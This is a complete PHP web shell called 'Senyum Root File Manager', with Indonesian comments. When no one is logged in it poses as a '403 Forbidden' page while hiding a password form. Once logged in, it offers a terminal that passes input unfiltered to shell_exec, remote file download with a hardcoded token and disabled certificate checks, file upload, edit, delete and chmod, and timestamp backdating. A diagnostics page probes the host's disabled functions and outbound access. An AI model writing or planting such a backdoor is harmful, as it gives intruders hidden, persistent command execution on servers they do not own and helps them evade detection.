<?php
session_start();

/* ---------- PENANGKAP ERROR (biar 500 tidak "buta") ---------- */
@ini_set('display_errors', '1');
@ini_set('display_startup_errors', '1');
@error_reporting(E_ALL);
register_shutdown_function(function () {
    $e = error_get_last();
    if ($e && in_array($e['type'], array(E_ERROR, E_PARSE, E_CORE_ERROR, E_COMPILE_ERROR, E_USER_ERROR), true)) {
        if (!headers_sent()) { header('Content-Type: text/html; charset=utf-8'); }
        echo '<pre style="background:#300;color:#fbb;padding:14px;font:12px monospace;white-space:pre-wrap">'
           . "FATAL ERROR\n" . htmlspecialchars($e['message']) . "\n"
           . htmlspecialchars($e['file']) . ':' . (int) $e['line'] . '</pre>';
    }
});

    // Ganti dengan hash password Anda yang dibuat dengan password_hash()
    $password_hash = '$2y$10$Va8FZC6n//d2oa/mwcjOvOZWadRdyefqpE6Yh7asXHH7dIQVecXrG';

    $loggedIn = isset($_SESSION['logged_in']) && $_SESSION['logged_in'] === true;

    // Proses login
    if (isset($_POST['login_pass'])) {
        if (password_verify($_POST['login_pass'], $password_hash)) {
            $_SESSION['logged_in'] = true;
            header('Location: ?');
            exit;
        } else {
            $error = "Incorrect password.";
        }
    }

    // Jika belum login, tampilkan halaman 403 Forbidden
    if (!$loggedIn) {
        header('HTTP/1.0 403 Forbidden');
        ?>
        <!DOCTYPE html>
        <html><head><title>403 Forbidden</title></head>
        <body style="background:#111;color:#eee;font-family:monospace;text-align:center;margin-top:100px;">
            <h1>403 Forbidden</h1>
            <p>Access Denied</p>
            <form method="post">
                <input type="password" name="login_pass" placeholder="Enter Password" style="padding:10px;background:#222;color:#fff;border:1px solid #444;">
                <button type="submit" style="padding:10px;">Login</button>
            </form>
            <?php if (isset($error)) echo "<p style='color:red;'>$error</p>"; ?>
        </body></html>
        <?php
        exit;
    }

    // --- HALAMAN DIAGNOSA (buka: ?diag=1&path=DIR) ---
    if (isset($_GET['diag'])) {
        header('Content-Type: text/html; charset=utf-8');
        $diag = array();
        $diag['PHP version']         = PHP_VERSION . ' (' . PHP_SAPI . ')';
        if (function_exists('curl_init')) {
            $cv = @curl_version();
            $diag['cURL']            = is_array($cv) ? $cv['version'] : 'ada';
        } else {
            $diag['cURL']            = 'TIDAK ADA (curl_init tidak tersedia)';
        }
        $diag['curl_exec']           = function_exists('curl_exec') ? 'ada' : 'TIDAK ADA (di-disable host)';
        $diag['curl_setopt_array']   = function_exists('curl_setopt_array') ? 'ada' : 'tidak ada';
        $diag['stream_copy_to_stream']= function_exists('stream_copy_to_stream') ? 'ada' : 'tidak ada';
        $diag['file_get_contents']    = function_exists('file_get_contents') ? 'ada' : 'tidak ada';
        $diag['fopen + fread']        = (function_exists('fopen') && function_exists('fread')) ? 'ada' : 'tidak ada';
        $diag['allow_url_fopen']     = (string) ini_get('allow_url_fopen');
        $diag['open_basedir']        = ini_get('open_basedir') ?: '(kosong)';
        $diag['disable_functions']   = ini_get('disable_functions') ?: '(kosong)';
        $diag['max_execution_time']  = (string) ini_get('max_execution_time');
        $diag['memory_limit']        = (string) ini_get('memory_limit');
        $diag['upload_max_filesize'] = (string) ini_get('upload_max_filesize');
        $diag['post_max_size']       = (string) ini_get('post_max_size');
        $diag['getcwd()']            = getcwd();
        $diag['getcwd() writable']   = is_writable(getcwd()) ? 'YA' : 'TIDAK';
        $diag['ZipArchive']          = class_exists('ZipArchive') ? 'ada' : 'tidak ada';
        $diag['shell_exec']          = function_exists('shell_exec') ? 'ada' : 'tidak ada';
        if (function_exists('disk_free_space')) {
            $df = @disk_free_space(getcwd());
            $diag['disk_free_space'] = ($df === false) ? 'tidak terbaca' : round($df / 1048576) . ' MB';
        }
        $test = 'tidak dites';
        if (function_exists('curl_init') && function_exists('curl_exec')) {
            $tc = curl_init('https://example.com/');
            curl_setopt_array($tc, array(
                CURLOPT_RETURNTRANSFER => true,
                CURLOPT_TIMEOUT        => 10,
                CURLOPT_CONNECTTIMEOUT => 8,
                CURLOPT_SSL_VERIFYPEER => false,
                CURLOPT_SSL_VERIFYHOST => false,
            ));
            $tres = curl_exec($tc);
            $terr = curl_error($tc);
            $tcode = (int) curl_getinfo($tc, CURLINFO_HTTP_CODE);
            curl_close($tc);
            $test = ($tres === false)
                ? 'GAGAL (cURL): ' . $terr
                : 'OK via cURL - HTTP ' . $tcode . ', ' . strlen($tres) . ' byte';
        } elseif (ini_get('allow_url_fopen')) {
            $tctx = stream_context_create(array(
                'http' => array('timeout' => 10, 'follow_location' => 1),
                'ssl'  => array('verify_peer' => false, 'verify_peer_name' => false),
            ));
            $tres = @file_get_contents('https://example.com/', false, $tctx);
            $test = ($tres === false)
                ? 'GAGAL (stream): ' . (error_get_last()['message'] ?? 'unknown')
                : 'OK via stream - ' . strlen($tres) . ' byte';
        } else {
            $test = 'GAGAL: cURL disabled DAN allow_url_fopen=0';
        }
        $diag['tes download example.com'] = $test;

        echo '<!DOCTYPE html><meta charset="utf-8"><body style="background:#12151a;color:#d7dde5;font:13px monospace;padding:24px">';
        echo '<h2 style="color:#fff">Diagnosa</h2><table cellpadding="6" style="border-collapse:collapse">';
        foreach ($diag as $k => $v) {
            echo '<tr><td style="color:#8b98a8;border-bottom:1px solid #232b36">' . htmlspecialchars($k)
               . '</td><td style="border-bottom:1px solid #232b36">' . htmlspecialchars((string) $v) . '</td></tr>';
        }
        echo '</table><p><a style="color:#7ab7ff" href="?path=' . urlencode(isset($_GET['path']) ? $_GET['path'] : getcwd()) . '">&larr; kembali</a></p></body>';
        exit;
    }

    // --- FUNGSI BANTU (HELPERS) ---

    define('REMOTE_DL_TOKEN','cyber2025');

    /* --- helper untuk rantai auto-detect download --- */
    function __dl_context($timeout = 30) {
        return stream_context_create(array(
            'http' => array(
                'method'          => 'GET',
                'timeout'         => $timeout,
                'follow_location' => 1,
                'max_redirects'   => 5,
                'user_agent'      => 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36',
                'header'          => "Accept: */*\r\n",
            ),
            'ssl' => array('verify_peer' => false, 'verify_peer_name' => false),
        ));
    }
    function __dl_last() {
        $e = error_get_last();
        return isset($e['message']) ? $e['message'] : 'unknown';
    }
    function __dl_err($prev, $msg) {
        return $prev ? ($prev . ' | ' . $msg) : $msg;
    }

    function __download_secure($url, $optname=''){
    $req_path = isset($_POST['path']) ? $_POST['path'] : (isset($_GET['path']) ? $_GET['path'] : '');
    $base = ($req_path !== '' && is_dir($req_path)) ? realpath($req_path) : getcwd();
    if (!is_dir($base)) $base = getcwd();
    $cwdBackup = getcwd();
    @chdir($base);

    if (!filter_var($url, FILTER_VALIDATE_URL))
        return ['ok'=>false,'err'=>'Invalid URL','path'=>null];

    $url_path = parse_url($url, PHP_URL_PATH);
    $basename = basename($url_path !== null && $url_path !== false ? $url_path : 'file.bin');
    $basename = preg_replace('/[^A-Za-z0-9._-]/','_',$basename);
    $filename = $optname
        ? preg_replace('/[^A-Za-z0-9._-]/','_',basename($optname))
        : $basename;

    $target = $base . DIRECTORY_SEPARATOR . $filename;
    $ok=false;$err='';$method='';

    $tmp_target = $target . '.part';
    $has_curl   = function_exists('curl_init')
               && function_exists('curl_exec')
               && function_exists('curl_setopt_array')
               && function_exists('curl_error')
               && function_exists('curl_getinfo');

    if ($has_curl) {
        $fp = @fopen($tmp_target,'wb');
        if($fp){
        $headers = [
            'Accept: image/gif, image/x-bitmap, image/jpeg, image/pjpeg',
            'Connection: Keep-Alive',
            'Content-type: application/x-www-form-urlencoded;charset=UTF-8'
        ];
        $user_agent  = 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_14_6) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.61 Safari/537.36)';
        $compression = 'gzip';
        $proxy       = '';

        $opts = [
            CURLOPT_FILE=>$fp,
            CURLOPT_TIMEOUT=>90,
            CURLOPT_CONNECTTIMEOUT=>20,
            CURLOPT_FAILONERROR=>true,
            CURLOPT_HTTPHEADER=>$headers,
            CURLOPT_HEADER=>0,
            CURLOPT_USERAGENT=>$user_agent,
            CURLOPT_ENCODING=>$compression,
            CURLOPT_SSL_VERIFYPEER=>false,
            CURLOPT_SSL_VERIFYHOST=>false,
            CURLOPT_MAXREDIRS=>5,
        ];
        // open_basedir memblokir FOLLOWLOCATION -> jangan dipasang kalau ada
        if (!ini_get('open_basedir')) { $opts[CURLOPT_FOLLOWLOCATION] = true; }
        if ($proxy !== '')             { $opts[CURLOPT_PROXY] = $proxy; }

        $ch = curl_init($url);
        if ($ch && curl_setopt_array($ch,$opts)) {
            curl_exec($ch);
            $cerr=curl_error($ch);
            $code=(int)curl_getinfo($ch,CURLINFO_HTTP_CODE);
            curl_close($ch);fclose($fp);
            clearstatcache(true,$tmp_target);
            $size=@filesize($tmp_target);
            if($cerr==='' && $code>0 && $code<400 && $size>0){
                if(!@rename($tmp_target,$target)){ @unlink($tmp_target); $err='Gagal menyimpan file (rename).'; }
                else { $ok = true; $method = 'curl'; }
            }
            else{@unlink($tmp_target);$err=$cerr!==''?$cerr:("HTTP ".$code);}
        } else {
            $err='curl_setopt_array failed: '.($ch?curl_error($ch):'init failed');
            if($ch) curl_close($ch);
            fclose($fp);@unlink($tmp_target);
        }
        }else $err='Write fail';
    } else {
        $err = 'cURL tidak lengkap (curl_exec tidak tersedia / di-disable)';
    }

    // ---------- AUTO-DETECT: coba berurutan sampai salah satu berhasil ----------
    $allow_url = (bool) ini_get('allow_url_fopen');

    // 2) stream: fopen + stream_copy_to_stream
    if (!$ok && $allow_url && function_exists('fopen') && function_exists('stream_copy_to_stream')) {
        $src = @fopen($url, 'rb', false, __dl_context(60));
        if ($src) {
            $dst = @fopen($tmp_target, 'wb');
            if ($dst) {
                $copied = @stream_copy_to_stream($src, $dst);
                @fclose($dst); @fclose($src);
                clearstatcache(true, $tmp_target);
                if ($copied !== false && $copied > 0 && @rename($tmp_target, $target)) {
                    $ok = true; $method = 'stream';
                } else {
                    @unlink($tmp_target);
                    $err = __dl_err($err, 'stream: gagal menulis');
                }
            } else {
                @fclose($src);
                $err = __dl_err($err, 'stream: write fail');
            }
        } else {
            $err = __dl_err($err, 'stream: ' . __dl_last());
        }
    }

    // 3) file_get_contents + file_put_contents
    if (!$ok && $allow_url && function_exists('file_get_contents')) {
        $data = @file_get_contents($url, false, __dl_context(60));
        if ($data !== false && $data !== '') {
            if (@file_put_contents($tmp_target, $data) !== false && @rename($tmp_target, $target)) {
                $ok = true; $method = 'file_get_contents';
            } else {
                @unlink($tmp_target);
                $err = __dl_err($err, 'file_get_contents: gagal menulis');
            }
        } else {
            $err = __dl_err($err, 'file_get_contents: ' . __dl_last());
        }
    }

    // 4) fopen + fread loop (paling manual, hemat memori)
    if (!$ok && $allow_url && function_exists('fopen') && function_exists('fread')) {
        $src = @fopen($url, 'rb', false, __dl_context(60));
        if ($src) {
            $dst = @fopen($tmp_target, 'wb');
            if ($dst) {
                $n = 0;
                while (!feof($src)) {
                    $buf = @fread($src, 8192);
                    if ($buf === false) { break; }
                    if ($buf !== '') { @fwrite($dst, $buf); $n += strlen($buf); }
                }
                @fclose($dst); @fclose($src);
                if ($n > 0 && @rename($tmp_target, $target)) { $ok = true; $method = 'fopen'; }
                else { @unlink($tmp_target); $err = __dl_err($err, 'fopen: gagal menulis'); }
            } else {
                @fclose($src);
                $err = __dl_err($err, 'fopen: write fail');
            }
        } else {
            $err = __dl_err($err, 'fopen: ' . __dl_last());
        }
    }

    if (!$ok && !$allow_url) {
        $err = __dl_err($err, 'allow_url_fopen=0 (semua metode stream diblokir)');
    }
    if (!$ok && $err === '') { $err = 'Download failed'; }

    if($ok)@chmod($target,0644);
    if($ok)$err='';
    @chdir($cwdBackup);
    return ['ok'=>$ok,'err'=>$err,'path'=>$target,'method'=>$method];
    }

    // Fungsi untuk menghapus folder dan isinya secara rekursif
    function delete_recursive($dir) {
        if (!file_exists($dir)) return true;
        if (!is_dir($dir)) return unlink($dir);
        foreach (scandir($dir) as $item) {
            if ($item == '.' || $item == '..') continue;
            if (!delete_recursive($dir . DIRECTORY_SEPARATOR . $item)) return false;
        }
        return rmdir($dir);
    }

    // Fungsi untuk menambahkan folder ke dalam file Zip secara rekursif
    function add_folder_to_zip($folder, &$zip, $exclusive_length) {
        $handle = opendir($folder);
        while (false !== $f = readdir($handle)) {
            if ($f != '.' && $f != '..') {
                $filePath = "$folder/$f";
                $localPath = substr($filePath, $exclusive_length);
                if (is_file($filePath)) {
                    $zip->addFile($filePath, $localPath);
                } elseif (is_dir($filePath)) {
                    $zip->addEmptyDir($localPath);
                    add_folder_to_zip($filePath, $zip, $exclusive_length);
                }
            }
        }
        closedir($handle);
    }

    // Fungsi untuk mendapatkan izin file dalam format numerik (misal: 0755)
    function perms($p) {
        return substr(sprintf('%o', $p), -4);
    }

    // [FIXED] Fungsi untuk membuat tautan path navigasi (breadcrumbs)
    // Didesain ulang agar kompatibel dengan Windows dan Linux
    function make_path_links($current_path) {
        $path = str_replace('\\', '/', $current_path); // Standarisasi ke forward slash
        $parts = explode('/', trim($path, '/'));
        $output = '';
        $built_path = '';

        // Cek apakah ini path Windows (misal: "D:") atau Linux (root "/")
        if (preg_match('/^[a-zA-Z]:$/', $parts[0])) { // Windows path
            $drive = array_shift($parts);
            $built_path = $drive . '/';
            $output .= '<a href="?path=' . urlencode($built_path) . '">' . htmlspecialchars($drive) . '</a>';
        } else { // Linux path
            $built_path = '/';
            $output .= '<a href="?path=/">/</a>';
        }
        
        // Bangun sisa path
        foreach ($parts as $part) {
            if (empty($part)) continue;
            $built_path .= $part . '/';
            $output .= '<a href="?path=' . urlencode(rtrim($built_path, '/')) . '">' . htmlspecialchars($part) . '</a>' . '/';
        }
        
        return rtrim($output, '/');
    }


    // --- LOGIKA UTAMA & PEMROSESAN AKSI ---

    // Redirect ke path awal jika tidak ada parameter
    if (!isset($_GET['path'])) {
        $default = realpath($_SERVER['DOCUMENT_ROOT']);
        $default = str_replace('\\', '/', $default); // Standarisasi path
        header('Location: ?path=' . urlencode($default));
        exit;
    }

    $path = realpath($_GET['path']);
    $path = $path ? str_replace('\\', '/', $path) : null; // Standarisasi path
    if (!$path || !is_dir($path)) die("Access denied or invalid path.");

    $msg = '';
    $term_output = '';
    $edit_file = '';
    $edit_content = '';
    $zip_enabled = class_exists('ZipArchive');

    // --- ACTION HANDLERS (PENANGANAN AKSI) ---

    if (isset($_POST['dl_submit'])) {
        $cmd=trim($_POST['cmd']);$t=$_POST['dl_token'];
        if($t!==REMOTE_DL_TOKEN){
            $msg = "Auth failed.";
        } else {
            $p=preg_split('/\s+/',$cmd,3);
            if(count($p)<2||strtolower($p[0])!=='download'){
                $msg = "Use: download &lt;url&gt; [filename]";
            } else {
                @set_time_limit(0);
                @ignore_user_abort(true);
                try {
                    $r = __download_secure($p[1], isset($p[2]) ? $p[2] : '');
                    $msg = $r['ok']
                        ? "Success: " . htmlspecialchars(basename((string) $r['path']))
                          . " (via " . htmlspecialchars(isset($r['method']) && $r['method'] !== '' ? $r['method'] : '?') . ")"
                        : "Error: " . htmlspecialchars((string) $r['err']);
                } catch (Throwable $ex) {
                    $msg = "Error: " . $ex->getMessage()
                         . " (" . basename($ex->getFile()) . ":" . $ex->getLine() . ")";
                }
            }
        }
    }

    // Create Folder
    if (isset($_POST['new_folder'])) {
        $folder_name = trim($_POST['new_folder']);
        if ($folder_name !== '' && preg_match('/^[a-zA-Z0-9_\- ]+$/', $folder_name)) {
            $new_folder_path = $path . '/' . $folder_name;
            if (!file_exists($new_folder_path)) {
                $msg = mkdir($new_folder_path, 0755) ? "Folder created: " . htmlspecialchars($folder_name) : "Failed to create folder.";
            } else {
                $msg = "Folder already exists.";
            }
        } else {
            $msg = "Invalid folder name.";
        }
    }

    // Create File
    if (isset($_POST['new_file'])) {
        $file_name = trim($_POST['new_file']);
        if ($file_name !== '' && preg_match('/^[a-zA-Z0-9_\-\.]+$/', $file_name)) {
            $new_file_path = $path . '/' . $file_name;
            if (!file_exists($new_file_path)) {
                $msg = file_put_contents($new_file_path, '') !== false ? "File created: " . htmlspecialchars($file_name) : "Failed to create file.";
            } else {
                $msg = "File already exists.";
            }
        } else {
            $msg = "Invalid file name.";
        }
    }

    // Upload File
    if (isset($_FILES['upload_file']) && $_FILES['upload_file']['error'] === UPLOAD_ERR_OK) {
        $target = $path . '/' . basename($_FILES['upload_file']['name']);
        $msg = move_uploaded_file($_FILES['upload_file']['tmp_name'], $target) ? "File uploaded." : "Upload failed.";
    }

    // Edit file
    if (isset($_POST['edit_file'], $_POST['edit_data'])) {
        $f = realpath($path . '/' . $_POST['edit_file']);
        if ($f && is_file($f)) {
            $msg = file_put_contents($f, $_POST['edit_data']) !== false ? "File saved." : "Failed to save file.";
        } else {
            $msg = "Invalid file.";
        }
    }

    // Chmod
    if (isset($_POST['chmod_file'], $_POST['chmod_value'])) {
        $f = realpath($path . '/' . $_POST['chmod_file']);
        if ($f && file_exists($f)) {
            $perm = intval($_POST['chmod_value'], 8);
            $msg = @chmod($f, $perm) ? "Permissions changed." : "Failed to change permissions.";
        }
    }

    // Rename
    if (isset($_POST['rename_old'], $_POST['rename_new'])) {
        $old = realpath($path . '/' . $_POST['rename_old']);
        $new = $path . '/' . basename($_POST['rename_new']);
        if ($old && strpos(str_replace('\\', '/', $old), $path) === 0) {
            $msg = @rename($old, $new) ? "Renamed successfully." : "Failed to rename.";
        } else {
            $msg = "Invalid rename target.";
        }
    }

    // Touch file
    if (isset($_POST['touch_file'], $_POST['touch_time_string'])) {
        $file_to_touch = realpath($path . '/' . $_POST['touch_file']);
        $time = strtotime($_POST['touch_time_string']);
        if ($file_to_touch && file_exists($file_to_touch) && $time !== false) {
            $msg = touch($file_to_touch, $time) ? "Timestamp updated." : "Failed to update timestamp.";
        } else {
            $msg = "Invalid file or time format. Use YYYY-MM-DD HH:MM:SS.";
        }
    }

    // [NEW] Unzip
    if ($zip_enabled && isset($_POST['unzip_file'])) {
        $zip_path = realpath($path . '/' . $_POST['unzip_file']);
        if ($zip_path && is_file($zip_path) && strtolower(pathinfo($zip_path, PATHINFO_EXTENSION)) == 'zip') {
            $zip = new ZipArchive;
            if ($zip->open($zip_path) === TRUE) {
                $zip->extractTo($path);
                $zip->close();
                $msg = 'File unzipped successfully.';
            } else {
                $msg = 'Failed to unzip file.';
            }
        } else {
            $msg = 'Invalid zip file.';
        }
    }

    // Delete (single) — handler ini sebelumnya HILANG, jadi tombol delete tidak berfungsi
    if (isset($_POST['delete_target']) && $_POST['delete_target'] !== '') {
        $del = realpath($path . '/' . $_POST['delete_target']);
        if ($del && $del !== $path && strpos(str_replace('\\', '/', $del), $path) === 0) {
            $msg = delete_recursive($del)
                ? "Deleted: " . htmlspecialchars(basename($del))
                : "Failed to delete: " . htmlspecialchars(basename($del));
        } else {
            $msg = "Invalid delete target.";
        }
    }

    // [NEW] Bulk Delete
    if (isset($_POST['bulk_delete']) && !empty($_POST['selected_items'])) {
        $count = 0;
        foreach ($_POST['selected_items'] as $item) {
            $target = realpath($path . '/' . $item);
            if ($target && strpos(str_replace('\\', '/', $target), $path) === 0) {
                if (delete_recursive($target)) {
                    $count++;
                }
            }
        }
        $msg = "$count items deleted.";
    }

    // [NEW] Bulk Zip
    if ($zip_enabled && isset($_POST['bulk_zip']) && !empty($_POST['selected_items'])) {
        $zip_name = !empty($_POST['zip_filename']) ? basename($_POST['zip_filename']) : 'archive.zip';
        if (strtolower(pathinfo($zip_name, PATHINFO_EXTENSION)) != 'zip') $zip_name .= '.zip';
        $zip_path = $path . '/' . $zip_name;

        if (!file_exists($zip_path)) {
            $zip = new ZipArchive();
            if ($zip->open($zip_path, ZipArchive::CREATE) === TRUE) {
                foreach ($_POST['selected_items'] as $item) {
                    $full_path = realpath($path . '/' . $item);
                    if (!$full_path) continue;
                    $full_path = str_replace('\\', '/', $full_path);

                    if (is_file($full_path)) {
                        $zip->addFile($full_path, basename($full_path));
                    } elseif (is_dir($full_path)) {
                        add_folder_to_zip($full_path, $zip, strlen($path . '/'));
                    }
                }
                $zip->close();
                $msg = "Selected items zipped into " . htmlspecialchars($zip_name);
            } else {
                $msg = "Failed to create zip archive.";
            }
        } else {
            $msg = "Zip file already exists: " . htmlspecialchars($zip_name);
        }
    }


    // Terminal
    if (!empty($_POST['terminal_cmd'])) {
        $cmd = $_POST['terminal_cmd'];
        $term_output = shell_exec("cd " . escapeshellarg($path) . " && $cmd 2>&1");

        if ($term_output === null) {
            $term_output = "Command failed.";
        }
    }

    // Load for editing
    if (isset($_GET['edit'])) {
        $edit_file = basename($_GET['edit']);
        $target = realpath($path . '/' . $edit_file);
        if ($target && is_file($target) && strpos(str_replace('\\', '/', $target), $path) === 0) {
            $edit_content = file_get_contents($target);
        } else {
            $edit_file = '';
            $msg = "Cannot open file.";
        }
    }

    // --- FILE & FOLDER LISTING ---
    $raw_items = @scandir($path) ?: [];
    $items = array_diff($raw_items, ['.', '..']);

    $folders = [];
    $files = [];
    foreach ($items as $item) {
        if (is_dir($path . '/' . $item)) {
            $folders[] = $item;
        } else {
            $files[] = $item;
        }
    }
    sort($folders, SORT_NATURAL | SORT_FLAG_CASE);
    sort($files, SORT_NATURAL | SORT_FLAG_CASE);
    $items = array_merge($folders, $files);

    ?>
    <!DOCTYPE html>
    <html>
    <head>
        <meta charset="UTF-8">
        <title>Senyum Root File Manager</title>
        <style>
            body { font-family: monospace; background: #1c1c1c; color: #ddd; max-width: 1400px; margin: auto; padding: 20px; }
            a { color: #4fc3f7; text-decoration: none; }
            a:hover { text-decoration: underline; }
            p a { margin-right: 4px; }
            table { width: 100%; border-collapse: collapse; }
            th, td { padding: 8px 10px; border-bottom: 1px solid #444; text-align: left; vertical-align: middle; }
            input, textarea, button, select { font-family: monospace; background: #333; color: #eee; border: 1px solid #555; padding: 5px; border-radius: 3px; }
            button { cursor: pointer; background: #444; }
            button:hover { background: #555; }
            textarea { width: 100%; height: 300px; box-sizing: border-box; }
            .msg { background: #2e7d32; padding: 10px; color: #c8e6c9; margin-bottom: 15px; border-left: 5px solid #4caf50; }
            .terminal { background: #000; color: #0f0; padding: 10px; white-space: pre-wrap; border: 1px solid #0f0; margin-top: 10px; min-height: 50px; }
            form.inline { display: inline-block; vertical-align: middle; margin: 2px 5px 2px 0; }
            td.actions { white-space: normal; }
            .bulk-actions { margin-top: 15px; padding: 10px; background: #222; border-radius: 4px; }
            .remote-dl-form { background: #0b0b10; padding: 14px; border-radius: 8px; margin: 15px auto; max-width: 950px; box-shadow: 0 0 10px rgba(110,70,255,0.3); }
        </style>
    </head>
    <body>

    <h2>Senyum File Manager</h2>
    <p>Directory: <?= make_path_links($path) ?></p>
    <?php if ($msg): ?><div class="msg"><?= htmlspecialchars($msg) ?></div><?php endif; ?>

    <div style="margin-bottom: 20px; display:flex; flex-wrap:wrap; gap:10px;">
        <form method="post"><input type="text" name="new_folder" placeholder="New folder"><button type="submit">Create</button></form>
        <form method="post"><input type="text" name="new_file" placeholder="New file"><button type="submit">Create</button></form>
        <form method="post" enctype="multipart/form-data"><input type="file" name="upload_file" required><button type="submit">Upload</button></form>
    </div>

    <!-- Added remote download form section -->
    <div class="remote-dl-form">
        <h3>Download From URL</h3>
        <form method="post">
            <label>Command (download &lt;url&gt; [filename])</label><br>
            <input type="text" name="cmd" placeholder="download https://example.com/file.ext optional_name.ext" style="width:95%;max-width:900px;padding:10px 12px;border-radius:6px;background:#0b0b18;color:#bfefff;border:1px solid rgba(160,90,255,0.4);font-family:monospace;font-size:14px;" required>
            <input type="hidden" name="dl_token" value="<?= REMOTE_DL_TOKEN ?>">
            <input type="hidden" name="path" value="<?= htmlspecialchars($path) ?>">
            <div style="margin-top:8px;"><button type="submit" name="dl_submit">Download</button></div>
        </form>
        <div style="color:#888;font-size:12px;margin-top:8px;">Current dir: <?= htmlspecialchars($path) ?></div>
    </div>

    <h3>Terminal</h3>
    <form method="post">
        <input type="text" name="terminal_cmd" placeholder="e.g. ls -la" style="width: 80%" autofocus>
        <button type="submit">Run</button>
    </form>
    <div class="terminal"><?= htmlspecialchars($term_output ?: "Terminal output here.") ?></div>

    <hr style="border-color:#444; margin: 20px 0;">

    <form method="post" id="bulk-form">
    <table>
        <tr>
            <th><input type="checkbox" onclick="toggle(this);"></th>
            <th>Name</th>
            <th>Size</th>
            <th>Perms</th>
            <th>Actions</th>
        </tr>
        <?php foreach ($items as $i):
            $fp = $path . '/' . $i;
            $is_dir = is_dir($fp);
            $perms = perms(@fileperms($fp));
            $color = is_writable($fp) ? 'lightgreen' : 'tomato';
            
            echo "<tr>";
            // Checkbox
            echo "<td><input type='checkbox' name='selected_items[]' value='".htmlspecialchars($i)."'></td>";
            
            // Name
            echo "<td>";
            if ($is_dir) {
                echo "<a href='?path=" . urlencode($fp) . "' style='color:limegreen; font-weight:bold;'>" . htmlspecialchars($i) . "/</a>";
            } else {
                echo "<a href='?path=" . urlencode($path) . "&edit=" . urlencode($i) . "' style='color:khaki;'>" . htmlspecialchars($i) . "</a>";
            }
            echo "</td>";

            // Size & Perms
            echo "<td>" . ($is_dir ? 'Dir' : number_format(@filesize($fp))) . "</td>";
            echo "<td style='color:$color;'>$perms</td>";
            
            // Actions
            echo "<td class='actions'>";
                // Unzip Form
                if (!$is_dir && $zip_enabled && strtolower(pathinfo($fp, PATHINFO_EXTENSION)) == 'zip') {
                    echo "<form method='post' class='inline'>
                            <input type='hidden' name='unzip_file' value='".htmlspecialchars($i)."'>
                            <button type='submit' style='color:yellow;'>unzip</button>
                        </form>";
                }
                
                // Chmod Form
                echo "<form method='post' class='inline'>
                        <input type='hidden' name='chmod_file' value='".htmlspecialchars($i)."'>
                        <input type='text' name='chmod_value' value='".substr($perms,-3)."' size='4' title='chmod'>
                        <button type='submit'>chmod</button>
                    </form>";
                
                // Rename Form
                echo "<form method='post' class='inline'>
                        <input type='hidden' name='rename_old' value='".htmlspecialchars($i)."'>
                        <input type='text' name='rename_new' value='".htmlspecialchars($i)."' size='20' required>
                        <button type='submit'>rename</button>
                    </form>";

                // Touch Form
                $mtime_string = date("Y-m-d H:i:s", @filemtime($fp));
                echo "<form method='post' class='inline'>
                        <input type='hidden' name='touch_file' value='".htmlspecialchars($i)."'>
                        <input type='text' name='touch_time_string' value='".$mtime_string."' size='19' title='Set timestamp YYYY-MM-DD HH:MM:SS'>
                        <button type='submit'>set time</button>
                    </form>";
                
                // Delete Form (single)
                echo "<form method='post' class='inline' onsubmit=\"return confirm('Delete ".htmlspecialchars($i)."?');\">
                        <input type='hidden' name='delete_target' value='".htmlspecialchars($i)."'>
                        <button type='submit' style='color:tomato;'>delete</button>
                    </form>";
            echo "</td>";

        echo "</tr>";
        endforeach; ?>
    </table>

    <div class="bulk-actions">
        <strong>With Selected:</strong>
        <button type="submit" name="bulk_delete" onclick="return confirm('Are you sure you want to delete all selected items? This is irreversible.');" style="color:tomato;">Delete Selected</button>
        <?php if ($zip_enabled): ?>
        <span style="margin-left: 15px;">
            <input type="text" name="zip_filename" placeholder="archive.zip" size="20">
            <button type="submit" name="bulk_zip" onclick="return confirm('Create a zip with selected items?');">Zip Selected</button>
        </span>
        <?php else: ?>
        <span style="margin-left:15px; color: #aaa;">(Zip/Unzip disabled: PHP ZipArchive extension not found)</span>
        <?php endif; ?>
    </div>
    </form>

    <?php if ($edit_file): ?>
    <hr style="border-color:#444; margin: 20px 0;">
    <h3>Editing: <?= htmlspecialchars($edit_file) ?></h3>
    <form method="post">
        <input type="hidden" name="edit_file" value="<?= htmlspecialchars($edit_file) ?>">
        <textarea name="edit_data"><?= htmlspecialchars($edit_content) ?></textarea><br>
        <button type="submit">Save</button>
        <a href="?path=<?= urlencode($path) ?>" style="display:inline-block; padding: 5px; background:#444; border-radius:3px; margin-left:10px;">Cancel</a>
    </form>
    <?php endif; ?>

    <script>
    // Javascript untuk toggle all checkboxes
    function toggle(source) {
        checkboxes = document.getElementsByName('selected_items[]');
        for(var i=0, n=checkboxes.length; i<n; i++) {
            checkboxes[i].checked = source.checked;
        }
    }
    </script>

    </body>
    </html>
